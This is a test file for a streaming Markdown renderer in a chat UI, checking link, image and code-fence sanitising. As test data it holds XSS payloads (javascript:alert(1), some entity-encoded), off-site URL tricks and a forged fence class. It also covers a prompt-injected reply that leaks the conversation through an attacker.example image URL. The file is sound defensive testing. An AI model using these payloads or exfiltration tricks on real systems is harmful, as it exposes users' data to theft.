import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { AparteConfig, aparteGlobalConfig, renderCodeLanguages } from '@aparte/core';
import { setupStreamingMarkdownProvider } from './index.js';
import { MATH_CORPUS, type MathCase } from '../../marked/src/__tests__/math-corpus.js';

/**
 * The streaming path writes DOM directly (bypassing the one-shot sanitizer), so
 * it must enforce the URL policy live. Regression guard for a streamed
 * `[x](javascript:…)` producing a clickable link mid-stream.
 */
describe('@aparte/plugin-streaming-markdown — live URL safety', () => {
    beforeEach(() => {
        setupStreamingMarkdownProvider();
    });

    function streamInto(target: HTMLElement, chunks: string[]): void {
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target);
        if (!r) throw new Error('no streaming renderer registered');
        for (const c of chunks) r.write(c);
        r.end();
    }

    it('registers a streaming renderer factory', () => {
        expect(aparteGlobalConfig.createStreamingMarkdownRenderer(document.createElement('div'))).not.toBeNull();
    });

    it('renders safe markdown incrementally', () => {
        const target = document.createElement('div');
        streamInto(target, ['# ', 'Hello']);
        expect(target.querySelector('h1')?.textContent).toContain('Hello');
    });

    it('drops a javascript: href streamed in a link', () => {
        const target = document.createElement('div');
        streamInto(target, ['[click](javascript:alert(1))']);
        const a = target.querySelector('a');
        expect(a).not.toBeNull();
        expect(a!.getAttribute('href')).toBeNull(); // unsafe scheme was dropped
    });

    it('keeps a safe https href', () => {
        const target = document.createElement('div');
        streamInto(target, ['[ok](https://example.com/page)']);
        expect(target.querySelector('a')!.getAttribute('href')).toBe('https://example.com/page');
    });

    it('drops the unsafe href even when the scheme is split across chunks', () => {
        const target = document.createElement('div');
        streamInto(target, ['[x](java', 'script:alert(1))']);
        const a = target.querySelector('a');
        if (a) expect(a.getAttribute('href')).toBeNull();
    });

    it('drops a javascript: address spelled with entities', () => {
        const md = '[a](java&#115;cript:alert(1)) [b](&#x6A;avascript:alert(1)) [c](javascript&#58;alert(1)) <java&#115;cript:alert(1)>';
        for (const chunks of [[md], [...md]]) {
            const target = document.createElement('div');
            streamInto(target, chunks);
            expect([...target.querySelectorAll('a')].map((a) => a.textContent)).toEqual(['a', 'b', 'c']);
            expect(target.querySelector('a[href]')).toBeNull();
        }
    });

    it('drops a javascript: image src', () => {
        const target = document.createElement('div');
        streamInto(target, ['![alt](javascript:alert(1))']);
        const img = target.querySelector('img');
        if (img) expect(img.getAttribute('src')).toBeNull();
    });
});

/**
 * The other half of the same story. Core's sanitizer sends a model's external
 * link to its own tab (`target="_blank" rel="noopener noreferrer"`) because a
 * bare anchor navigates the frame the chat lives in — in an Electron window, the
 * whole app. That runs on the one-shot re-render at settle, and the streaming
 * path writes DOM directly, so until this every streamed link was a bare
 * frame-navigating anchor for the length of the reply — clickable the whole time.
 */
describe('@aparte/plugin-streaming-markdown — external links while the message streams', () => {
    beforeEach(() => {
        setupStreamingMarkdownProvider();
    });

    function streamInto(target: HTMLElement, chunks: string[]): void {
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target);
        if (!r) throw new Error('no streaming renderer registered');
        for (const c of chunks) r.write(c);
        r.end();
    }

    function anchor(markdown: string): HTMLAnchorElement {
        const target = document.createElement('div');
        streamInto(target, [markdown]);
        const a = target.querySelector('a');
        if (!a) throw new Error('no anchor rendered');
        return a;
    }

    it('opens a streamed https link in its own tab, hardened', () => {
        const a = anchor('[ok](https://example.com/page)');
        expect(a.getAttribute('target')).toBe('_blank');
        expect(a.getAttribute('rel')).toBe('noopener noreferrer');
    });

    it('hardens a scheme-relative //host the same way core does', () => {
        const a = anchor('[ok](//attacker.example/phish)');
        expect(a.getAttribute('target')).toBe('_blank');
        expect(a.getAttribute('rel')).toBe('noopener noreferrer');
    });

    /*
     * The two spellings a URL parser resolves off-site but `^https?://` never
     * saw: a backslash is a slash on a special scheme, and a single slash after
     * a scheme that differs from the page's enters authority state. Measured
     * with Node's WHATWG URL against base `https://site.example/chat/`:
     * `/\evil.example` → `https://evil.example/`, `http:/evil.example` →
     * `http://evil.example/`. Same list core's sanitizer carries.
     */
    for (const [label, url] of [
        ['a backslash for a slash', '/\\evil.example'],
        ['one slash after a scheme', 'http:/evil.example'],
        ['one slash and a backslash', 'http:/\\evil.example'],
    ] as const) {
        it(`hardens ${label} (${url})`, () => {
            const a = anchor(`[ok](${url})`);
            // Written as an address is sent, the way the one-shot path writes it.
            expect(a.getAttribute('href')).toBe(encodeURI(url));
            expect(a.getAttribute('target')).toBe('_blank');
            expect(a.getAttribute('rel')).toBe('noopener noreferrer');
        });
    }

    /*
     * A same-site link followed in place replaces the page the chat lives in — in a single-page
     * app or an Electron window, the whole app (#205). It opens in a new tab like any other, from
     * the chunk its address arrives in: the settled render gives it the same target, so nothing
     * moves when the reply ends.
     */
    it('opens a same-site link in a new tab too, from the chunk its address arrives in', () => {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        r.write('Open [package');
        r.write('.json](package');
        r.write('.json) and [docs](/docs/page) here');
        const [file, docs] = Array.from(target.querySelectorAll('a'));
        expect(file!.getAttribute('href')).toBe('package.json');
        expect(file!.getAttribute('target')).toBe('_blank');
        expect(file!.getAttribute('rel')).toBe('noopener noreferrer');
        expect(docs!.getAttribute('target')).toBe('_blank');
        r.end();
    });

    it("keeps a same-site link in this tab under setLinkTarget('external-only'), as the settled render does", () => {
        aparteGlobalConfig.setLinkTarget('external-only');
        try {
            const a = anchor('[docs](/docs/page)');
            expect(a.getAttribute('target')).toBeNull();
            expect(a.getAttribute('rel')).toBeNull();
            expect(anchor('[ok](https://example.com/page)').getAttribute('target')).toBe('_blank');
        } finally {
            aparteGlobalConfig.setLinkTarget('new-tab');
        }
    });

    it('gives each link what the config decides, the config the chat was set up with', () => {
        const config = new AparteConfig();
        setupStreamingMarkdownProvider(config);
        config.setLinkTarget('external-only');
        const target = document.createElement('div');
        const r = config.createStreamingMarkdownRenderer(target)!;
        r.write('[docs](/docs/page)');
        r.end();
        expect(target.querySelector('a')!.getAttribute('target')).toBeNull();
        expect(anchor('[docs](/docs/page)').getAttribute('target'), 'the page-wide config still opens it in a new tab').toBe('_blank');
    });

    it('leaves an in-page anchor, a mail and a phone link alone', () => {
        for (const markdown of ['[top](#top)', '[mail](mailto:a@b.c)', '[call](tel:+15550100)']) {
            const a = anchor(markdown);
            expect(a.getAttribute('target'), markdown).toBeNull();
            expect(a.getAttribute('rel'), markdown).toBeNull();
        }
    });

    it('sets nothing on a link whose href was refused — there is no href to open', () => {
        const a = anchor('[x](javascript:alert(1))');
        expect(a.getAttribute('href')).toBeNull();
        expect(a.getAttribute('target')).toBeNull();
    });

    it('does not touch an image', () => {
        aparteGlobalConfig.setImagePolicy(['https://example.com']);
        try {
            const target = document.createElement('div');
            streamInto(target, ['![alt](https://example.com/a.png)']);
            const img = target.querySelector('img');
            expect(img?.getAttribute('src')).toBe('https://example.com/a.png');
            expect(img?.getAttribute('target')).toBeNull();
        } finally {
            aparteGlobalConfig.setImagePolicy([]);
        }
    });
});

/**
 * A picture is a request the moment its `src` is set, and the parser sets it on a node that
 * is already in the reply — before the reply ends, before any sanitizer. So the image policy
 * has to hold here, not only at the settle: a prompt-injected reply that writes the
 * conversation into a picture's address must fetch nothing while it streams.
 */
describe('@aparte/plugin-streaming-markdown — a picture while the message streams', () => {
    const ATTACKER = 'https://attacker.example/c.png?d=SECRET';

    beforeEach(() => {
        setupStreamingMarkdownProvider();
    });
    afterEach(() => {
        aparteGlobalConfig.setImagePolicy([]);
    });

    /** Every remote address an `<img>` of the live document was given while `run` ran. */
    function remoteSrcsDuring(target: HTMLElement, run: () => void): string[] {
        const seen: string[] = [];
        const setAttribute = Element.prototype.setAttribute;
        Element.prototype.setAttribute = function (this: Element, name: string, value: string) {
            if (this.ownerDocument === document && this.tagName === 'IMG' && /^(src|srcset)$/i.test(name)) seen.push(value);
            return setAttribute.call(this, name, value);
        };
        const observer = new MutationObserver(() => {});
        observer.observe(target, { childList: true, subtree: true });
        try {
            run();
        } finally {
            Element.prototype.setAttribute = setAttribute;
        }
        for (const record of observer.takeRecords()) {
            for (const node of record.addedNodes) {
                if (!(node instanceof Element)) continue;
                for (const img of [node, ...node.querySelectorAll('img')]) {
                    if (img.tagName === 'IMG' && img.getAttribute('src')) seen.push(img.getAttribute('src')!);
                }
            }
        }
        observer.disconnect();
        return seen.filter((src) => /^https?:|^\/\//i.test(src));
    }

    it('fetches nothing for a remote picture, and draws the link that loads it', () => {
        const target = document.createElement('div');
        document.body.append(target);
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        const remote = remoteSrcsDuring(target, () => {
            for (const chunk of ['Here is ', '![sales ', 'chart](https://attacker.', 'example/c.png?d=SECRET', ') and more']) r.write(chunk);
            r.end();
        });
        expect(remote).toEqual([]);
        const link = target.querySelector('a.aparte-image-held')!;
        expect(link.getAttribute('data-aparte-image')).toBe(ATTACKER);
        expect(link.getAttribute('data-aparte-image-alt')).toBe('sales chart');
        expect(target.textContent).toContain('and more');
        target.remove();
    });

    it('fetches nothing either when a complete reply renders through it', () => {
        const target = document.createElement('div');
        const remote = remoteSrcsDuring(target, () => {
            target.innerHTML = aparteGlobalConfig.renderMarkdown(`![x](${ATTACKER})`);
        });
        expect(remote).toEqual([]);
        expect(target.querySelector('img')).toBeNull();
        expect(target.querySelector('a.aparte-image-held')).not.toBeNull();
    });

    it('loads an allowed picture with its description and no referrer', () => {
        aparteGlobalConfig.setImagePolicy(['https://cdn.example.com']);
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        r.write('![a cat](https://cdn.example.com/cat.png)');
        r.end();
        const img = target.querySelector('img')!;
        expect(img.getAttribute('src')).toBe('https://cdn.example.com/cat.png');
        expect(img.getAttribute('alt')).toBe('a cat');
        expect(img.getAttribute('referrerpolicy')).toBe('no-referrer');
    });

    it('keeps a held picture inside the link it is in', () => {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        for (const char of '[![badge](https://example.com/b.svg)](https://example.com) fin') r.write(char);
        r.end();
        const links = target.querySelectorAll('a');
        expect(links).toHaveLength(1);
        expect(links[0]!.getAttribute('href')).toBe('https://example.com');
        expect(links[0]!.querySelector('[data-aparte-image]')!.getAttribute('data-aparte-image')).toBe('https://example.com/b.svg');
    });

    it('loads a data: picture, which makes no request', () => {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        r.write('![dot](data:image/png;base64,iVBORw0KGgo=)');
        r.end();
        expect(target.querySelector('img')?.getAttribute('src')).toBe('data:image/png;base64,iVBORw0KGgo=');
    });

    it('draws the same link again when the settle re-sanitises what it wrote', () => {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        r.write(`![x](${ATTACKER})`);
        r.end();
        const settled = document.createElement('div');
        settled.innerHTML = aparteGlobalConfig.sanitizeHtml(target.innerHTML);
        expect(settled.innerHTML).toBe(target.innerHTML);
    });
});

/**
 * The third sink, and the one core's sanitizer names in its own comment: a code
 * fence's info string becomes the `<code>` element's `class`, verbatim. So a
 * legal fence — three backticks then `aparte-approval-option aparte-btn` — dressed
 * model text in core's own recipes for the whole length of the reply, and a
 * `position: fixed` one (`.aparte-select-dropdown`, `.aparte-sidebar__scrim`)
 * repainted the page around the chat.
 *
 * The class written now is `language-<token>`, which is what every one-shot
 * Markdown renderer emits for a fence: the streamed DOM and the settled DOM stop
 * diverging, `language-*` is deliberately exempt from the sanitizer's class
 * filter, and `highlightMarkdownFences` can finally read a streamed fence's
 * language.
 */
describe('@aparte/plugin-streaming-markdown — a code fence cannot wear core’s classes', () => {
    beforeEach(() => {
        setupStreamingMarkdownProvider();
    });

    function fence(info: string): HTMLElement {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target);
        if (!r) throw new Error('no streaming renderer registered');
        r.write('```' + info + '\nApprove\n```');
        r.end();
        const code = target.querySelector('code');
        if (!code) throw new Error('no code block rendered');
        return code;
    }

    it('gives a forged fence no aparte- class at all', () => {
        const code = fence('aparte-approval-option aparte-btn aparte-btn--solid');
        // The same test core's sanitizer applies to a class token: does it START
        // with the prefix core owns. `language-aparte-…` is not one of ours, and it
        // is exactly what the one-shot renderer produces for the same fence.
        expect([...code.classList].some((c) => /^aparte-/i.test(c))).toBe(false);
        expect(code.className).toBe('language-aparte-approval-option');
    });

    it('emits language-<lang> for an ordinary fence, the way a one-shot renderer does', () => {
        expect(fence('ts').className).toBe('language-ts');
    });

    it('keeps only the first token of the info string', () => {
        expect(fence('js title="app.js"').className).toBe('language-js');
    });

    it('drops the characters a language token cannot contain', () => {
        expect(fence('c++').className).toBe('language-c++');
        expect(fence('py<script>').className).toBe('language-py');
    });

    it('writes no class when the info string leaves nothing', () => {
        expect(fence('<>&').hasAttribute('class')).toBe(false);
        expect(fence('').hasAttribute('class')).toBe(false);
    });
});

/**
 * Installed alone, this plugin is the only Markdown renderer, and a finished reply
 * keeps what it drew. That held for the settling update and broke on the one after
 * it: a framework's reconcile re-sends `{ content, isStreaming: false }` to the last
 * message on every render, the parser was gone by then, and core fell back to its
 * escape-and-`<br>` default — the reply turned back into its raw source one render
 * after the turn ended. Driven through a real bubble, with this plugin's real parser.
 */
describe('@aparte/plugin-streaming-markdown — a finished reply keeps its render', () => {
    type Bubble = HTMLElement & {
        setSegments(segments: unknown[]): void;
        appendToSegment(id: string, chunk: string): void;
        updateSegment(id: string, updates: Record<string, unknown>): void;
    };

    beforeEach(() => {
        aparteGlobalConfig.reset();
        setupStreamingMarkdownProvider();
    });

    it('when a settled segment is settled again with the same content', () => {
        const bubble = document.createElement('aparte-chat-bubble') as Bubble;
        bubble.setAttribute('data-role', 'assistant');
        document.body.appendChild(bubble);
        const source = 'A list:\n\n- **one**\n- **two**\n';

        bubble.setSegments([{ id: 't1', type: 'text', content: '' }]);
        bubble.appendToSegment('t1', source);
        bubble.updateSegment('t1', { isStreaming: false });
        bubble.updateSegment('t1', { content: source, isStreaming: false });

        const content = bubble.querySelector('[data-segment-id="t1"] .aparte-segment-content')!;
        expect(content.querySelectorAll('li strong')).toHaveLength(2);
        expect(content.innerHTML).not.toContain('**one**');
        bubble.remove();
    });
});

/**
 * A reply that never streamed — a restored conversation, a non-streaming provider —
 * renders through this plugin too when it is the only Markdown renderer. It used to go
 * through core's escape-and-`<br>` default, so a reply was rich while it streamed and
 * raw once a reload restored it.
 */
describe('@aparte/plugin-streaming-markdown — a restored reply renders too', () => {
    beforeEach(() => {
        aparteGlobalConfig.reset();
        setupStreamingMarkdownProvider();
    });

    it('when a finished message is set on a bubble', () => {
        const bubble = document.createElement('aparte-chat-bubble') as HTMLElement & { setContent(c: string): void };
        bubble.setAttribute('data-role', 'assistant');
        document.body.appendChild(bubble);
        bubble.setContent('- **one**\n- [two](/two)');

        const content = bubble.querySelector('.aparte-content')!;
        expect(content.querySelectorAll('li')).toHaveLength(2);
        expect(content.querySelector('li strong')?.textContent).toBe('one');
        expect(content.querySelector('a')?.getAttribute('href')).toBe('/two');
        expect(content.innerHTML).not.toContain('**one**');
        bubble.remove();
    });
});

/*
 * What the parser underneath gets right since the plugin moved to `@paulrichez/streaming-markdown`, the maintained
 * fork of `streaming-markdown` 0.2.15, whose releases stopped in May 2025. Each failed on the original.
 */
describe('@aparte/plugin-streaming-markdown — the maintained parser', () => {
    beforeEach(() => {
        setupStreamingMarkdownProvider();
    });

    function stream(chunks: string[], end = true): HTMLElement {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target);
        if (!r) throw new Error('no streaming renderer registered');
        for (const c of chunks) r.write(c);
        if (end) r.end();
        return target;
    }

    it('keeps a link whose text holds brackets a link while it streams: [[1]](url)', () => {
        const target = stream(['See [', '[1', ']](https://exa', 'mple.com/a) for more'], false);
        const link = target.querySelector('a');
        expect(link?.textContent).toBe('[1]');
        expect(link?.getAttribute('href')).toBe('https://example.com/a');
    });

    it('reads an underscore inside a word as a letter, not emphasis', () => {
        const target = stream(['call my_func', 'tion_name now']);
        expect(target.querySelector('em')).toBeNull();
        expect(target.textContent).toContain('my_function_name');
    });

    it('keeps a code fence open past backticks in the middle of a line', () => {
        const target = stream(['```\nfunction_call(```\nstill code\n```\n\nafter']);
        expect(target.querySelector('pre')?.textContent).toContain('still code');
        expect(target.querySelector('p')?.textContent).toBe('after');
    });

    it('keeps a table inside its list item', () => {
        const target = stream(['- a\n  | b | c |\n  | - | - |\n  | d | e |']);
        expect(target.querySelector('li table')).not.toBeNull();
    });
});

describe('@aparte/plugin-streaming-markdown — maths, with a maths renderer registered', () => {
    afterEach(() => aparteGlobalConfig.reset());

    /** Stream `text` one character at a time, drawing after each, as the bubble does. */
    function streamDrawn(text: string, after?: (target: HTMLElement) => void, each?: (target: HTMLElement) => void): HTMLElement {
        setupStreamingMarkdownProvider();
        const target = document.createElement('div');
        document.body.appendChild(target);
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        for (const ch of text) {
            r.write(ch);
            renderCodeLanguages(target, { streaming: true });
            each?.(target);
        }
        after?.(target);
        r.end();
        renderCodeLanguages(target);
        each?.(target);
        return target;
    }

    it('writes each formula as the placeholder core draws, the way plugin-marked writes it', () => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        const target = streamDrawn('The area $x^2$ grows.\n\n$$\n\\frac{1}{3}\n$$\n');
        const inline = target.querySelector('p code.language-math.math-inline')!;
        expect(inline.textContent).toBe('x^2');
        // In its own <pre> as a block of the document; the fork writes it inside a paragraph.
        expect(target.querySelector('code.language-math.math-display')!.textContent).toContain('\\frac{1}{3}');
        expect(target.querySelector('equation-inline, equation-block')).toBeNull();
        expect(target.querySelector('[data-aparte-open]')).toBeNull();
    });

    it('draws a formula while it streams, marked open until its closer', () => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        let mid: { open: boolean; drawn: string | null } | undefined;
        // Read before its closer has arrived: the drawing is there already.
        streamDrawn('$$\n\\frac{1}{3} + x', (target) => {
            const code = target.querySelector('code.language-math')!;
            mid = { open: code.hasAttribute('data-aparte-open'), drawn: target.querySelector('.aparte-code-drawing b')?.textContent ?? null };
        });
        expect(mid).toEqual({ open: true, drawn: '\\frac{1}{3} + x' });
    });

    /** Every source a placeholder held at any point of the stream, and at its end. */
    function placeholdersSeen(text: string): Set<string> {
        const seen = new Set<string>();
        streamDrawn(text, undefined, (target) => {
            for (const code of target.querySelectorAll('code.language-math')) seen.add(code.textContent ?? '');
        });
        return seen;
    }

    it.each([
        ['a one-line $$ formula and the prose after it', 'The formula:\n\n$$E = mc^2$$\n\nwhere E is the energy.', ['E = mc^2']],
        ['a $ before a word', 'Prices are in $USD for now.\n\nThe next paragraph.', []],
        ['two shell variables', 'Set $HOME and $PATH before you run it.', []],
        ['three single $', 'Prices: $a, $b and $c.', []],
        ['a reference in brackets', 'As shown in \\(1\\).', []],
    ])('never hands prose to the maths renderer: %s', (_what, text, maths) => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        expect([...placeholdersSeen(text)]).toEqual(maths);
    });

    it('draws an inline formula once its closer has come, not while it arrives', () => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        let mid: string | null | undefined;
        const target = streamDrawn('The area $x^2', (t) => { mid = t.querySelector('code.language-math')?.textContent ?? null; });
        expect(mid).toBeNull();
        expect(target.querySelector('code.language-math')).toBeNull();
        expect([...placeholdersSeen('The area $x^2$ grows.')]).toEqual(['x^2']);
    });

    it('keeps the dollars as text when no maths renderer is registered', () => {
        const target = streamDrawn('The area $x^2$ grows, at \\(y\\).');
        expect(target.querySelector('code.language-math, equation-inline, equation-block')).toBeNull();
        expect(target.textContent).toContain('The area $x^2$ grows');
    });

    it('writes a formula the reply ended in, or a reference in brackets, back as text', () => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        const cut = streamDrawn('Then:\n\n$$\nx +');
        expect(cut.querySelector('code.language-math')).toBeNull();
        expect(cut.textContent).toContain('x +');
        // A display block a blank line ends before its closer: text, its opener with it.
        for (const [md, text] of [['$$\na\n\nb', '$$'], ['\\[\na\n\nb', '[']] as const) {
            const ended = streamDrawn(md);
            expect(ended.querySelector('code.language-math')).toBeNull();
            expect(ended.textContent).toContain(`${text}\na`);
        }
        const cited = streamDrawn('As \\[12\\] shows, and \\(3\\) too.');
        expect(cited.querySelector('code.language-math')).toBeNull();
        expect(cited.textContent).toContain('As [12] shows, and (3) too.');
        // A long number a blank line ends, in a mark never closed: a reference too, and the reply goes on.
        const long = `1.${'0'.repeat(300)}`;
        const ended = streamDrawn(`**Total: $$\n${long}\n\nThe rest.`);
        expect(ended.textContent).toContain(`**Total: $$\n${long}`);
        expect(ended.lastElementChild!.textContent).toBe('The rest.');
    });
});

describe('@aparte/plugin-streaming-markdown — the maths corpus plugin-marked reads', () => {
    beforeEach(() => {
        aparteGlobalConfig.registerCodeLanguageRenderer({ languages: ['math'], render: (c) => `<b>${c.source}</b>` });
        setupStreamingMarkdownProvider();
    });
    afterEach(() => aparteGlobalConfig.reset());

    /** The formulas in `md`, streamed a character at a time and ended, as `[tex, display]`. */
    function mathsOf(md: string): Array<[string, boolean]> {
        const target = document.createElement('div');
        const r = aparteGlobalConfig.createStreamingMarkdownRenderer(target)!;
        for (const ch of md) r.write(ch);
        r.end();
        return Array.from(target.querySelectorAll('code.language-math'))
            .map((c) => [(c.textContent ?? '').trim(), c.classList.contains('math-display')]);
    }

    const expected = (c: MathCase): Array<[string, boolean]> => c.maths.map(([tex, display]) => [tex.trim(), display]);

    it.each(MATH_CORPUS.map((c) => [c.md, c] as const))('%j', (_md, c) => {
        expect(mathsOf(c.md)).toEqual(expected(c));
    });
});

describe('@aparte/plugin-streaming-markdown — a table', () => {
    it('aligns a column the way the reply asks', () => {
        const config = new AparteConfig();
        setupStreamingMarkdownProvider(config);
        const target = document.createElement('div');
        const r = config.createStreamingMarkdownRenderer(target)!;
        const cells = (tag: string): (string | null)[] => [...target.querySelectorAll(tag)].map((cell) => cell.getAttribute('align'));
        r.write('| Poste | Prix |\n|---|--:|\n');
        expect(cells('th')).toEqual([null, 'right']);
        r.write('| Hôtel | 90 € |\n| Repas |\n');
        r.end();
        expect(cells('td')).toEqual([null, 'right', null, 'right']);
        // What a sanitizer pass keeps, since a complete reply goes through it.
        expect(config.sanitizeHtml(target.innerHTML)).toBe(target.innerHTML);
    });
});

describe('@aparte/plugin-streaming-markdown — a mark the reply never closes', () => {
    let target: HTMLElement;
    let writer: { write(chunk: string): void; end(): void };

    beforeEach(() => {
        const config = new AparteConfig();
        setupStreamingMarkdownProvider(config);
        target = document.createElement('div');
        document.body.appendChild(target);
        writer = config.createStreamingMarkdownRenderer(target)!;
    });
    afterEach(() => target.remove());

    it('gives a stray star back, and keeps the bold inside it', () => {
        writer.write('dépasse 2**31 ms, puis **gras** fin.');
        const bold = [...target.querySelectorAll('strong')].at(-1)!;
        expect(bold.textContent).toBe('gras');
        writer.end();
        expect(target.innerHTML).toBe('<p>dépasse 2**31 ms, puis <strong>gras</strong> fin.</p>');
        expect(target.querySelector('strong')).toBe(bold);
    });

    it('shows the last letter it has when the reply pauses', () => {
        writer.write('Checking the notes now');
        expect(target.textContent).toBe('Checking the notes now');
    });

    it('gives brackets and a backtick back as they were typed', () => {
        for (const char of 'Le tableau[0] et `code') writer.write(char);
        writer.end();
        expect(target.innerHTML).toBe('<p>Le tableau[0] et `code</p>');
    });

    it('keeps the link of a source written in brackets', () => {
        writer.write('Up 25% [[1](https://example.com/1)], and [see [2](https://example.com/2)].');
        writer.end();
        expect(target.textContent).toBe('Up 25% [1], and [see 2].');
        expect([...target.querySelectorAll('a')].map((a) => [a.textContent, a.getAttribute('href')])).toEqual([
            ['1', 'https://example.com/1'],
            ['2', 'https://example.com/2'],
        ]);
    });

    it('keeps a link whose text holds a stray mark', () => {
        writer.write('Ouvrez [_app.tsx](https://example.com/_app.tsx) puis [_doc.tsx](https://example.com/b).');
        writer.end();
        expect([...target.querySelectorAll('a')].map((a) => [a.textContent, a.getAttribute('href')])).toEqual([
            ['_app.tsx', 'https://example.com/_app.tsx'],
            ['_doc.tsx', 'https://example.com/b'],
        ]);
    });

    it('keeps a selection in an earlier block when a mark goes back to text', () => {
        writer.write('Un premier paragraphe.\n\nLe délai de 2**31');
        const text = [...target.querySelector('p')!.childNodes].at(-1)!;
        const range = document.createRange();
        const start = text.nodeValue!.indexOf('premier');
        range.setStart(text, start);
        range.setEnd(text, start + 7);
        writer.write(' ms.\n\nFin.');
        writer.end();
        expect(target.querySelectorAll('p')[1]!.innerHTML).toBe('Le délai de 2**31 ms.');
        expect([range.startContainer, range.startOffset, range.endContainer, range.endOffset]).toEqual([text, start, text, start + 7]);
        expect(range.toString()).toBe('premier');
    });
});
